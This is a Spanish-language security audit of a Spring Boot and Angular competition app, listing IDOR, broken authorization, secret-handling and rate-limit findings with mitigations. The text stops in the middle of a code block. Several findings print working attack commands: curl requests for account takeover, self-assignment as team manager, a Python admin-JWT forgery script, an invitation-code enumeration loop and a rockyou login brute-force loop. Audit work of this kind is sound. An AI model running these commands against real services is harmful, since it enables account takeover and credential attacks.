# Auditoría de Seguridad — 2026-05-02

## Resumen ejecutivo

- **Fecha:** 2026-05-02
- **Auditor:** security-auditor (red-team)
- **Scope:** Backend `Desktop/compapptition/api` (Spring Boot 4.0.2 / Java 21) + Frontend `Desktop/compapptition/front-web` (Angular 21.2) + configuración (`.env`, `application.properties`, `pom.xml`, `package.json`)
- **Veredicto:** 🔴 **Vulnerabilidades críticas — NO ABRIR A USUARIOS REALES en este estado**

El proyecto tiene una arquitectura RBAC bien pensada en `RbacService` y se aplica correctamente en muchos endpoints (Competición, Evento, Equipo plantilla). Sin embargo, hay **agujeros de autorización catastróficos** en zonas críticas (`UsuarioController` completo sin `@PreAuthorize`, varios endpoints "consultivos" sin RBAC, `LogController.obtenerPorEntidad` accesible a cualquier autenticado), un **secret leak masivo** (`.env` con credenciales productivas de DB hosting compartido y JWT secret en disco — protegido por `.gitignore` pero presente en el filesystem del proyecto y trivialmente filtrable), y un puñado de problemas estructurales (cookie SameSite no configurada, JWT en URL en SSE, refresh token también guardado en localStorage anulando la cookie HttpOnly, CORS regex `localhost:*` aceptando cualquier puerto en producción).

| Severidad | Cantidad | Ejemplos representativos |
|---|---|---|
| 🔴 Crítico | 7 | S-1 IDOR completo en /usuarios, S-2 secrets en `.env`, S-3 BFLA cambiar password ajena, S-4 BFLA editar/borrar equipo ajeno, S-5 BFLA asignar manager arbitrario, S-6 BOLA en GETs detalle, S-7 logs de cualquier entidad |
| 🟠 Alto | 9 | S-8 JWT en URL SSE, S-9 ddl-auto=update + show-sql en prod, S-10 DevTools en runtime, S-11 sin rate-limit en login/recuperar/codigo, S-12 codigoInvitacion siempre expuesto, S-13 cambiar estado cuenta sin auth, S-14 ImagenController sin rate-limit y sin user-scope, S-15 Calendario sin RBAC, S-16 actualizar competición usuarioId trusted |
| 🟡 Medio | 8 | S-17 refresh token en localStorage, S-18 password mínima 6 chars, S-19 enumeración por mensaje "El nombre de usuario ya está en uso" en registro, S-20 cookie sin SameSite, S-21 logs de hs_err en repo, S-22 CORS allowedOriginPatterns localhost:* en prod, S-23 JwtAuthenticatorFilter swallow, S-24 sin lockout intentos fallidos |
| 🔵 Bajo / Defensa en profundidad | 6 | S-25 falta de headers de seguridad, S-26 no se rota refresh en login, S-27 no se invalida JWT al cambiar password, S-28 falta CSP, S-29 BOPLA esAdminSistema en UsuarioDTO, S-30 logging.level DEBUG por defecto |

**Total: 30 hallazgos.**

---

## Threat model resumen

**Activos críticos:**
1. **Credenciales de usuario** (BCrypt en `usuario.password`, refresh tokens UUID en `refresh_token`).
2. **Datos personales** (email, nombre, apellidos, mensajería 1-a-1).
3. **JWT secret HS512** (firma simétrica → quien la posea puede emitir tokens válidos como cualquier usuario, **incluyendo `esAdminSistema=true`**).
4. **Credenciales de la BD MySQL hosting compartido** (compartida entre dev/prod aparente).
5. **Credenciales Cloudinary** (api key + secret).
6. **Códigos de invitación** de equipos privados (8 chars sobre alfabeto de 31 → ~31⁸ ≈ 8.5×10¹¹ ≈ ~40 bits).
7. **Logs de auditoría** (lectura permite inventariar la actividad del sistema).

**Actores:**
- **Anónimo:** sin JWT — debería poder solo `/auth/**`, `/clasificaciones/publicas`, `/deportes/**`.
- **Usuario autenticado básico:** JWT válido sin `esAdminSistema`, sin roles de competición.
- **Manager / árbitro / admin de competición:** JWT con claim `competiciones[]` que enumera sus roles.
- **Admin de sistema:** JWT con `esAdminSistema=true`.
- **Atacante con JWT robado** (XSS / device shared / git history): obtiene sesión completa hasta expiración (15 min access, 7 días refresh).
- **Atacante con `JWT_SECRET` filtrado:** game over — emite tokens arbitrarios firmados como cualquier usuario, válidos hasta expiración fijada por él.
- **Atacante con acceso al filesystem del proyecto:** tiene `.env` con DB password y JWT secret → game over absoluto.

**Superficies de exposición priorizadas:**
1. `/auth/login`, `/auth/registro`, `/auth/recuperar-password` (anónimo, sin throttling).
2. Todos los endpoints `/usuarios/{id}` (autenticado básico, sin chequeo de propiedad).
3. `/equipos/codigo/{codigo}` (autenticado, enumerable).
4. `/notificaciones/stream?token=...` (JWT en URL → logs/Referer/historial).
5. `/imagenes/upload` (autenticado básico, sin scope ni cuota).
6. SSE persistentes con timeout 30 min (recurso bloqueado por usuario).

---

## Hallazgos

### S-1 🔴 Crítico — IDOR completo en `UsuarioController`: cualquier autenticado lee/edita/borra/cambia password de cualquier usuario
**Categoría:** OWASP API1 (BOLA) + API3 (BOPLA) + API5 (BFLA)
**Ubicación:** `src/main/java/com/compapptition/api/controller/UsuarioController.java:34-90` y `service/UsuarioService.java:42-140`

**Descripción:**
`UsuarioController` no tiene **ni un solo `@PreAuthorize`** y los métodos del service solo usan el `id` del path como filtro de búsqueda. Combinado con que cualquier endpoint distinto de `/auth/**` solo requiere `isAuthenticated()` (`SecurityConfig.java:78`), un usuario autenticado básico puede:

| Endpoint | Impacto |
|---|---|
| `GET /usuarios/{id}` | Leer email, nombre, apellidos y `esAdminSistema` de cualquier usuario. |
| `GET /usuarios/buscar?username=X` | Idem por username (enumeración por dictionary attack). |
| `PUT /usuarios/{id}` | Cambiar nombre, apellidos y **email** de cualquier usuario (account takeover si después se usa "recuperar contraseña"). |
| `POST /usuarios/{id}/cambiar-password` | Requiere `passwordActual`, **pero** `UsuarioService.cambiarPassword` la valida contra el password del **usuario objetivo, no contra el del logado** (`UsuarioService.java:120`). Si el atacante conoce el password de la víctima por otra vía (p.ej. reset link interceptado), puede cambiárselo desde su sesión. **Más grave:** `passwordActual` no se valida contra el `Authentication` actual, así que con cualquier credencial filtrada el atacante actúa. |
| `DELETE /usuarios/{id}` | Desactivar la cuenta de cualquier usuario (DoS dirigido). |

**Vector de ataque:**
```bash
# Atacante autenticado como usuario "alice" obtiene email de Mario (id=1):
curl -H "Authorization: Bearer <jwt-de-alice>" \
     https://api.compapptition.com/usuarios/1
# {"id":1,"username":"mario","email":"mario@x.com","nombre":"...","esAdminSistema":true}

# Cambia el email de Mario a uno controlado:
curl -X PUT -H "Authorization: Bearer <jwt-de-alice>" \
     -H "Content-Type: application/json" \
     -d '{"email":"attacker@evil.com"}' \
     https://api.compapptition.com/usuarios/1

# Pide reset password con el nuevo email -> token llega al atacante.
curl -X POST -H "Content-Type: application/json" \
     -d '{"email":"attacker@evil.com"}' \
     https://api.compapptition.com/auth/recuperar-password

# DoS: desactiva la cuenta del admin del sistema:
curl -X DELETE -H "Authorization: Bearer <jwt-de-alice>" \
     https://api.compapptition.com/usuarios/1
```

**Impacto:** Confidencialidad (alto), integridad (alto), disponibilidad (alto). **Account takeover** completo de cualquier usuario, incluido el admin del sistema, por cualquier autenticado.
**Probabilidad:** Alta — endpoints públicos al estar el JWT (registro libre), exploits triviales con curl.

**Mitigación:**
```java
@RestController
@RequestMapping("/usuarios")
@RequiredArgsConstructor
public class UsuarioController {
    @GetMapping("/{id}")
    @PreAuthorize("hasRole('ADMIN_SISTEMA') or #id == authentication.principal.id")
    public ResponseEntity<UsuarioDTO> obtenerPorId(@PathVariable Long id) { ... }

    @GetMapping("/buscar")
    @PreAuthorize("hasRole('ADMIN_SISTEMA')")
    public ResponseEntity<UsuarioDTO> obtenerPorUsername(@RequestParam String username) { ... }

    @PutMapping("/{id}")
    @PreAuthorize("hasRole('ADMIN_SISTEMA') or #id == authentication.principal.id")
    public ResponseEntity<UsuarioDTO> actualizar(@PathVariable Long id, ...) { ... }

    @PostMapping("/{id}/cambiar-password")
    @PreAuthorize("#id == authentication.principal.id")    // nunca admin: el admin debe usar reset
    public ResponseEntity<Void> cambiarPassword(...) { ... }

    @DeleteMapping("/{id}")
    @PreAuthorize("hasRole('ADMIN_SISTEMA') or #id == authentication.principal.id")
    public ResponseEntity<Void> desactivar(...) { ... }
}
```
Adicionalmente, en `UsuarioService.cambiarPassword`, validar también que el `id` sea el del SecurityContext (defensa en profundidad — aunque ya lo cubra `@PreAuthorize`, evita errores en futuros refactors).

**Esfuerzo:** S (1-2h)
**Riesgo de regresión:** Bajo. Tests existentes de cambiar password siguen pasando; añadir un test `cuandoUsuarioCambiaPasswordDeOtro_then403`.

---

### S-2 🔴 Crítico — Credenciales productivas en `.env` (DB hosting compartido + JWT_SECRET) accesibles en el filesystem
**Categoría:** OWASP API8 (Security Misconfiguration) + Secrets Management
**Ubicación:** `Desktop/compapptition/api/.env`

> **NOTA DE REDACCIÓN (D31, 2 May 2026):** los valores reales de `DB_HOST`, `DB_PASS` y `JWT_SECRET` que originalmente acompañaban este apartado se han sustituido por placeholders `<…_REDACTED>`. La rotación efectiva en hosting compartido se ejecuta en el momento del despliegue beta 0.0.1 (no antes, para no invalidar las sesiones de las pruebas internas en curso). Hasta entonces el riesgo permanece aceptado en entorno de desarrollo local.

**Descripción:**
El fichero `.env` del backend contiene en texto plano (valores redactados):
```
DB_HOST=<DB_HOST_REDACTED>
DB_PORT=3306
DB_NAME=<DB_NAME_REDACTED>
DB_USER=<DB_USER_REDACTED>
DB_PASS=<DB_PASS_REDACTED>
JWT_SECRET=<JWT_SECRET_REDACTED>
```
Está cubierto por `.gitignore` (`### Variables de Entorno ### .env`) y `git ls-files` confirma que no está versionado **hoy**, pero:
1. Cualquier acceso al filesystem (compartir el repo, backup, AVT en el equipo, IDE remote, screenshot durante demo, etc.) entrega credenciales productivas reales contra el MySQL de hosting compartido expuesto en internet (`<DB_HOST_REDACTED>:3306`).
2. **Quien posea `JWT_SECRET` puede falsificar tokens HS512 firmados como cualquier usuario, incluyendo `esAdminSistema=true`**, válidos hasta la expiración que él decida (no hay revocación de access tokens).
3. Históricamente puede haber estado commiteado antes de que se añadiera al `.gitignore`. Verificar con `git log --all --diff-filter=A -- .env` y rotación si aparece.

**Vector de ataque:**
```python
# Con el JWT_SECRET filtrado (32 bytes base64 -> 64 bytes binario), HS512:
import jwt, time, base64
secret = base64.b64decode('<JWT_SECRET_REDACTED>')
token = jwt.encode({
    'sub': 'mario',
    'userId': 1,
    'esAdminSistema': True,
    'competiciones': [],
    'iat': int(time.time()),
    'exp': int(time.time()) + 3600*24*365  # un año
}, secret, algorithm='HS512')
# El atacante ya es admin de sistema vitalicio.
```
Con la DB password el atacante se conecta directamente (`mysql -h <DB_HOST_REDACTED> -u <DB_USER_REDACTED> -p`) y leerá/modifica datos de cualquier usuario, plantará admins, etc.

**Impacto:** Catastrófico (C/I/A) — compromiso total de la aplicación y de la BD productiva.
**Probabilidad:** Media-alta — un fichero `.env` con secrets en disco se filtra con frecuencia (push accidental, copia a la guía, screenshot durante TFG).

**Mitigación:**
1. **Rotar inmediatamente** la password de la BD MySQL en hosting compartido y el `JWT_SECRET` (regenerar `openssl rand -base64 64`).
2. **Mover `.env` fuera del repo** (p.ej. `~/.compapptition/api.env`) y referenciarlo con `spring.config.import=optional:file:${user.home}/.compapptition/api.env[.properties]` o pasar como variables de entorno de OS / contenedor.
3. **Revisar el historial de git** para confirmar que nunca se commiteó:
   ```bash
   git log --all --diff-filter=A -- .env .env.properties application.properties.local
   ```
   Si aparece, rotar TODO y considerar `git filter-repo` para purgar el historial (aunque ya esté en remote, hay que asumir filtrado).
4. **Para producción real:** Vault, AWS Secrets Manager, GitHub Actions secrets, o variables de entorno del PaaS — nunca un fichero plano en disco al lado del código.
5. Añadir `pre-commit hook` que bloquee patrones `JWT_SECRET=`, `DB_PASS=`, `cloudinary://` con `gitleaks` o similar.

**Esfuerzo:** M (rotación + scaffolding de secret management 2-4h)
**Riesgo de regresión:** Bajo si solo cambias dónde lee `.env`; alto si cambias también el `JWT_SECRET` (todas las sesiones se invalidan, requiere re-login global — aceptable porque está en pre-release).

---

### S-3 🔴 Crítico — `cambiarPassword` no comprueba que `id == authentication.principal.id`
**Categoría:** OWASP API1 (BOLA) — variante de S-1 con detalle propio
**Ubicación:** `controller/UsuarioController.java:72` + `service/UsuarioService.java:115-126`

**Descripción:**
Aunque `UsuarioService.cambiarPassword` valida que `passwordActual` coincida con la del usuario `id`, **el id viene del path y no se compara con el del JWT**. Esto significa que si el atacante consigue el password de la víctima por cualquier vía (BD comprometida en otro sitio, leak, brute force offline si tuviera el hash), puede cambiárselo y cerrar la cuenta a la víctima desde su propia sesión, sin levantar la alarma de "alguien hizo login con tu cuenta".

Además, `UsuarioService.cambiarPassword` **no revoca los refresh tokens existentes** del usuario tras cambiar la contraseña, así que las sesiones activas previas siguen funcionando — esto contrasta con `resetPassword` que sí los revoca (`AuthService.java:261`). Inconsistencia → si la víctima cambia su password porque sospecha compromiso, los refresh tokens del atacante siguen siendo válidos durante 7 días.

**Vector de ataque:**
```bash
# Atacante con (a) JWT propio + (b) password "leaked" de víctima:
curl -X POST -H "Authorization: Bearer <jwt-atacante>" \
     -H "Content-Type: application/json" \
     -d '{"passwordActual":"<password-victima>","passwordNuevo":"hacked2026"}' \
     https://api.compapptition.com/usuarios/<id-victima>/cambiar-password
# La víctima queda fuera de su cuenta sin saber por qué.
```

**Mitigación:** Cubierta por la mitigación de S-1 más:
```java
@Transactional
public void cambiarPassword(Long id, String passwordActual, String passwordNuevo) {
    Usuario usuario = ...;
    if (!passwordEncoder.matches(passwordActual, usuario.getPassword())) {
        throw new BadRequestException("La contraseña actual es incorrecta");
    }
    usuario.setPassword(passwordEncoder.encode(passwordNuevo));
    usuarioRepository.save(usuario);
    // ★ Revocar todas las sesiones activas (consistente con resetPassword):
    refreshTokenRepository.revocarTodosPorUsuario(usuario);
}
```

**Esfuerzo:** S
**Riesgo de regresión:** Bajo (efecto colateral deseable: forzar re-login al cambiar password).

---

### S-4 🔴 Crítico — `EquipoController.crear/actualizar/eliminar` sin RBAC: cualquier autenticado modifica equipos ajenos
**Categoría:** OWASP API5 (BFLA) + API1 (BOLA)
**Ubicación:** `controller/EquipoController.java:139, 154, 167`

**Descripción:**
`POST /equipos` (crear) está OK porque siempre asigna al usuario actual como creador. Pero `PUT /equipos/{id}` y `DELETE /equipos/{id}` **no tienen `@PreAuthorize`** y `EquipoService.actualizar/eliminar` **no comprueban si el usuario es creador, manager o admin de competición** — solo cargan la entidad y la modifican.

Implica:
- Cualquier autenticado puede renombrar el equipo de otro, cambiar su escudo, **convertirlo de privado a público (filtra el equipo en búsquedas) o de público a privado (genera un código nuevo, dejando al manager fuera de su propio canal de invitación)**.
- Cualquier autenticado puede eliminar un equipo siempre que no esté inscrito en ninguna competición activa (lo cual incluye cualquier equipo nuevo recién creado por otro usuario).

**Vector de ataque:**
```bash
# Listar equipos públicos (con cualquier JWT válido):
curl -H "Authorization: Bearer <jwt>" \
     "https://api.compapptition.com/equipos?search=&soloPublicos=true&page=0&size=10"

# Para un equipo cualquiera (id=42), renombrarlo a algo embarazoso:
curl -X PUT -H "Authorization: Bearer <jwt>" \
     -H "Content-Type: application/json" \
     -d '{"nombre":"DEFACED"}' \
     https://api.compapptition.com/equipos/42

# O eliminarlo si aún no está inscrito:
curl -X DELETE -H "Authorization: Bearer <jwt>" \
     https://api.compapptition.com/equipos/42
```

**Impacto:** Integridad (alto), reputación. Trolling masivo de equipos visibles.
**Probabilidad:** Alta — endpoints listados en navbar/competición, ids triviales de descubrir.

**Mitigación:**
```java
@PutMapping("{id}")
@PreAuthorize("@rbacService.puedeGestionarPlantilla(#id, authentication)")
public ResponseEntity<EquipoSimpleDTO> actualizar(...) { ... }

@DeleteMapping("/{id}")
@PreAuthorize("@rbacService.puedeGestionarPlantilla(#id, authentication)")
public ResponseEntity<Void> eliminar(...) { ... }
```
(`puedeGestionarPlantilla` ya cubre creador / manager / admin de competición — exactamente la semántica deseada.)

**Esfuerzo:** XS
**Riesgo de regresión:** Mínimo — mismas reglas que las de añadir/quitar jugadores que ya funcionan.

---

### S-5 🔴 Crítico — `POST /equipos/{id}/managers` sin `@PreAuthorize`: cualquier autenticado se hace manager
**Categoría:** OWASP API5 (BFLA) — Privilege escalation
**Ubicación:** `controller/EquipoController.java:303-310`

**Descripción:**
`asignarManager(equipoId, competicionId, usuarioId)` no tiene `@PreAuthorize` y `EquipoService.asignarManager` (l. 518) **no valida ningún permiso** — solo verifica que no exista la relación. Cualquier autenticado puede:
1. Hacerse a sí mismo manager de cualquier equipo en cualquier competición.
2. Como manager → al hacerse manager gana `puedeGestionarPlantilla` → puede añadir/quitar jugadores, regenerar código de invitación del equipo, etc.

**Vector de ataque:**
```bash
# Atacante (id=99) se hace manager del equipo 42 en la competición 7:
curl -X POST -H "Authorization: Bearer <jwt-atacante>" \
     "https://api.compapptition.com/equipos/42/managers?competicionId=7&usuarioId=99"

# A continuación añade un jugador fantasma a placer:
curl -X POST -H "Authorization: Bearer <jwt-atacante>" \
     -H "Content-Type: application/json" \
     -d '{"nombre":"Hacker","apellidos":"X","fotoUrl":null}' \
     https://api.compapptition.com/equipos/42/jugadores
```

**Impacto:** Integridad (alto). Escalada de privilegios horizontal/vertical sobre cualquier equipo del sistema.
**Probabilidad:** Alta.

**Mitigación:**
```java
@PostMapping("/{id}/managers")
@PreAuthorize("@rbacService.puedeGestionarPlantilla(#id, authentication) "
            + "and @rbacService.isAdminCompeticion(#competicionId, authentication)")
public ResponseEntity<Map<String,String>> asignarManager(...) { ... }
```
La doble condición evita que un manager existente "se promueva" en una competición ajena.

**Esfuerzo:** XS
**Riesgo de regresión:** Bajo (verificar que el flujo legítimo del frontend pasa el check; el creador del equipo + admin de la competición lo cumple por construcción).

---

### S-6 🔴 Crítico — BOLA en GETs de detalle (`/usuarios/{id}`, `/equipos/{id}/detalle`, `/jugadores/detalle/{id}`) — sin filtrado por miembro
**Categoría:** OWASP API1 (BOLA) + API3 (BOPLA)
**Ubicación:** `controller/UsuarioController.java:34`, `EquipoController.java:127`, `JugadorController.java:57`, `CompeticionController.java:93/104`, `EstadisticaController.java:varios`

**Descripción:**
Por defecto **cualquier autenticado puede consultar el detalle de cualquier entidad** (usuario, equipo, jugador, competición, evento, estadísticas) por id. El backend no filtra por "soy participante / soy miembro / soy creador". Eso convierte el sistema en una **base de datos abierta para todo registrado** — lo cual sí, es la regla habitual en muchas apps deportivas, pero combinado con los demás IDOR es un goteo de información.

Ejemplos:
- `GET /equipos/{id}/detalle` devuelve `EquipoDetalleDTO` que incluye **`codigoInvitacion`** (ver S-12) → todo registrado conoce el código de invitación de **cualquier equipo privado del sistema** simplemente con `for id in 1..N`.
- `GET /jugadores/detalle/{id}` devuelve `usuarioId` y `usuarioUsername` del usuario vinculado al jugador → enumeración de usuarios completos.
- `GET /usuarios/{id}` devuelve email + flag `esAdminSistema` → permite identificar admins del sistema y perfiles para spear phishing.

**Vector de ataque:**
```bash
# Enumera todos los equipos privados y captura sus códigos de invitación:
for id in $(seq 1 1000); do
  curl -s -H "Authorization: Bearer <jwt>" \
       https://api.compapptition.com/equipos/$id/detalle \
    | jq -r 'select(.publico==false) | "\(.id) \(.nombre) \(.codigoInvitacion)"'
done
# Ahora el atacante tiene todos los códigos de los equipos privados del sistema.
```

**Impacto:** Confidencialidad (medio-alto). Combinado con S-12 facilita el **bypass total del sistema de equipos privados** (decisión D22).
**Probabilidad:** Alta para el código de invitación; media para los demás detalles.

**Mitigación (mínima viable):**
- Para `/equipos/{id}/detalle`: filtrar `codigoInvitacion` en el mapper si el solicitante no es admin/manager/creador (ver S-12).
- Para `/usuarios/{id}`: ver S-1.
- Para `/jugadores/detalle/{id}`: añadir `@PreAuthorize` que exija ser miembro de alguna competición donde participe el equipo del jugador, o el propio usuario vinculado.
- Aceptar como "no fix" el resto si forman parte del modelo público (clasificaciones, eventos, equipos públicos), pero documentarlo explícitamente.

**Esfuerzo:** M (1d incluyendo refactor del mapper de equipo)
**Riesgo de regresión:** Medio — afecta a varias páginas frontend; revisar.

---

### S-7 🔴 Crítico — `LogController.obtenerPorEntidad` accesible a cualquier autenticado: filtra todo el log de auditoría
**Categoría:** OWASP API5 (BFLA) + API3 (BOPLA)
**Ubicación:** `controller/LogController.java:73`

**Descripción:**
```java
@GetMapping("/entidad/{entidad}/{entidadId}")
@PreAuthorize("isAuthenticated()")
public ResponseEntity<List<LogDTO>> obtenerPorEntidad(...)
```
Cualquier autenticado puede consultar la traza de auditoría completa de cualquier entidad: quién creó/editó/eliminó qué y cuándo, con la IP del usuario que lo hizo. Esto:
- Filtra direcciones IP de admins (vector de seguimiento / DoS dirigido).
- Permite reconstruir el grafo de actividad: qué admin opera qué competición, patrones temporales (mejor ventana de ataque), etc.
- En logs de cambio de password / cambio de email queda evidenciado el "quién" y "cuándo" → aceleración de ataques.

**Vector de ataque:**
```bash
curl -H "Authorization: Bearer <jwt>" \
     https://api.compapptition.com/logs/entidad/Usuario/1
# Devuelve histórico de modificaciones de la entidad Usuario id=1 con userId, ip, fecha.
```

**Mitigación:**
```java
@GetMapping("/entidad/{entidad}/{entidadId}")
@PreAuthorize("hasRole('ADMIN_SISTEMA')")    // o restringido a admins de la competición asociada
public ResponseEntity<List<LogDTO>> obtenerPorEntidad(...) { ... }
```
Si se quiere ofrecer "histórico de cambios" en la UI, hacerlo solo dentro de competición y con `isAdminCompeticion` (consistente con `/logs/competicion/{id}`).

**Esfuerzo:** XS
**Riesgo de regresión:** Bajo (nadie debería estar consumiendo este endpoint salvo admin).

---

### S-8 🟠 Alto — JWT en URL en SSE (`?token=`) → fuga por logs/Referer/historial
**Categoría:** OWASP API2 (Broken Authentication)
**Ubicación:** `config/JwtAuthenticatorFilter.java:124-132` + `front-web/src/app/core/services/notification.service.ts:38`

**Descripción:**
El SSE `/notificaciones/stream` acepta el access token por query param `?token=<jwt>` (ver decisión D18 — `EventSource` no permite Authorization header). Este patrón está **documentado en OWASP como anti-patrón** porque:
- Los servidores web (nginx/Apache/CloudFront) escriben **el path completo, query param incluido, en `access.log` por defecto**. Cualquiera con acceso a logs lee tokens.
- El navegador puede mandar la URL completa en la cabecera `Referer` cuando se navega después.
- El historial del navegador la guarda. Una pestaña incógnito reduce el riesgo, pero no es robusto.
- Las herramientas de monitoring/APM las capturan.

Aunque el access token expira en 15 min (mitigante), durante esa ventana la sesión es secuestrable.

**Vector de ataque:**
```
# Atacante tiene acceso a access.log de nginx:
GET /notificaciones/stream?token=eyJhbGc... HTTP/1.1
# Copia el token, lo usa hasta su expiración como cualquier API call.
```

**Mitigación (mejor a peor):**
1. **Cookie HttpOnly Secure SameSite=Strict** — el filtro ya soporta cookie `access_token` (l. 114-122). El backend solo necesita emitirla (hoy solo emite `refresh_token` en cookie). Habilita autenticación SSE sin query param. Frontend deja de pasar `?token=`.
2. Si imposible: usar `EventSource` polyfill que sí soporte headers (`event-source-polyfill`) y retirar el fallback `?token=`.
3. Documentar y reducir el TTL del access token específicamente para esta ruta (no trivial con HS512 sin claim custom).

**Mitigación recomendada (cookie):**
```java
// AuthController, en login/registro/refresh: emitir también access_token como cookie
private void addAccessTokenCookie(HttpServletResponse response, String accessToken, long ttlSeconds) {
    Cookie c = new Cookie("access_token", accessToken);
    c.setHttpOnly(true);
    c.setSecure(true);
    c.setPath("/");
    c.setMaxAge((int) ttlSeconds);
    response.addCookie(c);
    // Spring 6: usar ResponseCookie para SameSite=Strict
}
```
```typescript
// notification.service.ts: quitar ?token=
this.eventSource = new EventSource(`${this.base}/stream`, { withCredentials: true });
```
Y en `JwtAuthenticatorFilter` retirar el bloque "fallback `?token=`".

**Esfuerzo:** M (1d incluyendo tests)
**Riesgo de regresión:** Medio — el flujo SSE pasa a depender de la cookie; verificar CORS `withCredentials` (ya configurado).

---

### S-9 🟠 Alto — `spring.jpa.hibernate.ddl-auto=update` + `show-sql=true` en producción
**Categoría:** OWASP API8 (Security Misconfiguration)
**Ubicación:** `src/main/resources/application.properties:23-24`

**Descripción:**
- `ddl-auto=update` en producción: cualquier cambio del modelo Java (renombrado de columna, nueva tabla, índice nuevo) se aplica automáticamente al DDL en el siguiente arranque. Riesgos: borrado accidental de datos, downtime, modificaciones no auditadas. Hibernate además **nunca borra columnas viejas con `update`**, dejando esquema sucio (la decisión D22 ya lo evidencia: "Mario ejecutó `DROP COLUMN tipo` manualmente").
- `show-sql=true` + `format_sql=true`: imprime todas las queries SQL en logs. En producción esto:
  - Aumenta el volumen de logs ×10.
  - Si alguna query incluye datos sensibles concatenados (no veo casos, pero es defensa en profundidad), los filtra.
  - Drena rendimiento de I/O.
- `logging.level.com.compapptition.api=DEBUG` y `logging.level.org.springframework.security=DEBUG`: traza interna de seguridad en logs (a veces incluye headers).

**Vector de ataque:**
- Operacional: el día que alguien refactoriza una entidad y reinicia, la BD se queda en estado raro irreversible.
- Confidencialidad: logs verbose se filtran en SaaS de logging (Loggly, DataDog free tier...).

**Mitigación:**
```properties
# application-prod.properties (perfil prod):
spring.jpa.hibernate.ddl-auto=validate
spring.jpa.show-sql=false
spring.jpa.properties.hibernate.format_sql=false
logging.level.root=WARN
logging.level.com.compapptition.api=INFO
logging.level.org.springframework.security=WARN
```
Para el control de esquema usar **Flyway** o **Liquibase** (migrations versionadas en git).

**Esfuerzo:** M (introducir Flyway + 1ª migración baseline + perfiles `dev/prod`)
**Riesgo de regresión:** Medio (validar que `validate` no rompe el arranque; las primeras semanas dejar `none` mientras se baselina).

---

### S-10 🟠 Alto — `spring-boot-devtools` en runtime de producción
**Categoría:** OWASP API8 (Security Misconfiguration) + API9 (Improper Inventory)
**Ubicación:** `pom.xml:148-153`

**Descripción:**
DevTools incluye:
- LiveReload server abierto en :35729.
- Auto-restart al detectar cambios en classpath.
- Property defaults inseguros (e.g., desactiva caché de templates).
- En clases JNDI/H2 expone endpoints diagnósticos peligrosos.
Aunque está marcado `<scope>runtime</scope> <optional>true</optional>` (Spring Boot lo desactiva en `mvn package`/`bootJar` correctamente), **basta con ejecutar la app con `java -cp` o desde un IDE en modo dev sobre un host expuesto** para reactivarlo. La práctica es retirar la dependencia del POM productivo.

**Mitigación:**
```xml
<!-- En el módulo prod, quitar la dependencia. Si se quiere para dev, perfil maven: -->
<profiles>
  <profile>
    <id>dev</id>
    <dependencies>
      <dependency>
        <groupId>org.springframework.boot</groupId>
        <artifactId>spring-boot-devtools</artifactId>
        <scope>runtime</scope>
        <optional>true</optional>
      </dependency>
    </dependencies>
  </profile>
</profiles>
```

**Esfuerzo:** S
**Riesgo de regresión:** Mínimo.

---

### S-11 🟠 Alto — Sin rate-limiting en `/auth/login`, `/auth/recuperar-password`, `/equipos/codigo/{codigo}`, `/auth/registro`
**Categoría:** OWASP API4 (Unrestricted Resource Consumption) + API6 (Sensitive Business Flows)
**Ubicación:** Todo `controller/AuthController.java` y `EquipoController.java:69`

**Descripción:**
No existe ningún rate limiter (`Bucket4j`, `Resilience4j`, Spring Cloud Gateway, nginx config). Consecuencias:
- **`/auth/login`:** brute force ilimitado contra cualquier cuenta. La política de password permite 6 chars (S-18) → factible por dictionary.
- **`/auth/recuperar-password`:** envío masivo de emails (DoS al servidor SMTP de Mario, agotar cuota Gmail, fishing).
- **`/auth/registro`:** registro masivo de cuentas (basura en BD; agotamiento de espacio hosting compartido).
- **`/equipos/codigo/{codigo}`:** alfabeto de 31 chars × 8 posiciones = ~31⁸ ≈ 8.5×10¹¹ combinaciones. Sin throttling, un atacante puede enumerar. A 1000 req/s tarda ~27 años — no práctico hoy. Pero sin rate limit el coste cae rápido si crecen los equipos privados (cada nuevo equipo aumenta probabilidad de hit).
- Combinado con S-1 IDOR, el atacante puede trazar masivamente `GET /usuarios/{id}` para 1..N en segundos.

**Vector de ataque (login brute-force):**
```bash
for pw in $(cat rockyou.txt); do
  curl -s -o /dev/null -w "%{http_code} $pw\n" \
       -H "Content-Type: application/json" \
       -d "{\"usernameOrEmail\":\"mario\",\"password\":\"$pw\"}" \
       https://api.compapptition.com/auth/login
done | grep ^200
```

**Mitigación:**
1. **Bucket4j + Redis (o memoria) por IP + por usuario**:
```xml
<dependency>
  <groupId>com.bucket4j</groupId>
  <artifactId>bucket4j-core</artifactId>
  <version>8.10.1</version>
</dependency>
```
```java
@Component
public class RateLimitFilter extends OncePerRequestFilter {
    private final Map<String, Bucket> buckets = new ConcurrentHashMap<>();

    private Bucket newBucket(int capacity, Duration window) {
        return Bucket.builder()
                .addLimit(Bandwidth.classic(capacity,
                          Refill.intervally(capacity, window)))
                .build();
    }

    @Override protected void doFilterInternal(...) {
        String key = req.getRemoteAddr() + "|" + req.getRequestURI();
        Bucket bucket = switch (req.getRequestURI()) {
            case "/auth/login"               -> buckets.computeIfAbsent(key, k -> newBucket(5, Duration.ofMinutes(1)));
            case "/auth/recuperar-password"  -> buckets.computeIfAbsent(key, k -> newBucket(3, Duration.ofMinutes(5)));
            case "/auth/registro"            -> buckets.computeIfAbsent(key, k -> newBucket(3, Duration.ofHours(1)));
            default -> null;
        };
        if (bucket != null && !bucket.tryConsume(1)) {
            res.setStatus(429); return;
        }
        chain.doFilter(req, res);
    }
}
```
2. Para `/equipos/codigo/{codigo}`: bucket por IP con ~10 req/min — un cliente legítimo pega 1 código copiado, no necesita más.
3. Para login también añadir **lockout por usuario** (S-24) tras 10 intentos fallidos → email de aviso.

**Esfuerzo:** M (medio día)
**Riesgo de regresión:** Bajo, siempre que los thresholds sean amplios.

---

### S-12 🟠 Alto — `codigoInvitacion` siempre incluido en `EquipoDetalleDTO` para cualquier consultor
**Categoría:** OWASP API3 (BOPLA) + Combinable con S-6
**Ubicación:** `dto/equipoDTO/EquipoDetalleDTO.java:30` y `mapper/EquipoMapper`
**Decisión relacionada:** D22 establece "el código solo lo ve admin/manager".

**Descripción:**
El mapper devuelve siempre `codigoInvitacion` en el DTO de detalle, sin chequeo de permiso. Combinado con `GET /equipos/{id}/detalle` accesible a cualquier autenticado (S-6), **todo el sistema de equipos privados se evade**: basta enumerar ids 1..N para obtener todos los códigos.

**Vector de ataque:** ya descrito en S-6.

**Mitigación:**
Filtrar en el mapper o, más limpio, separar dos DTOs:
```java
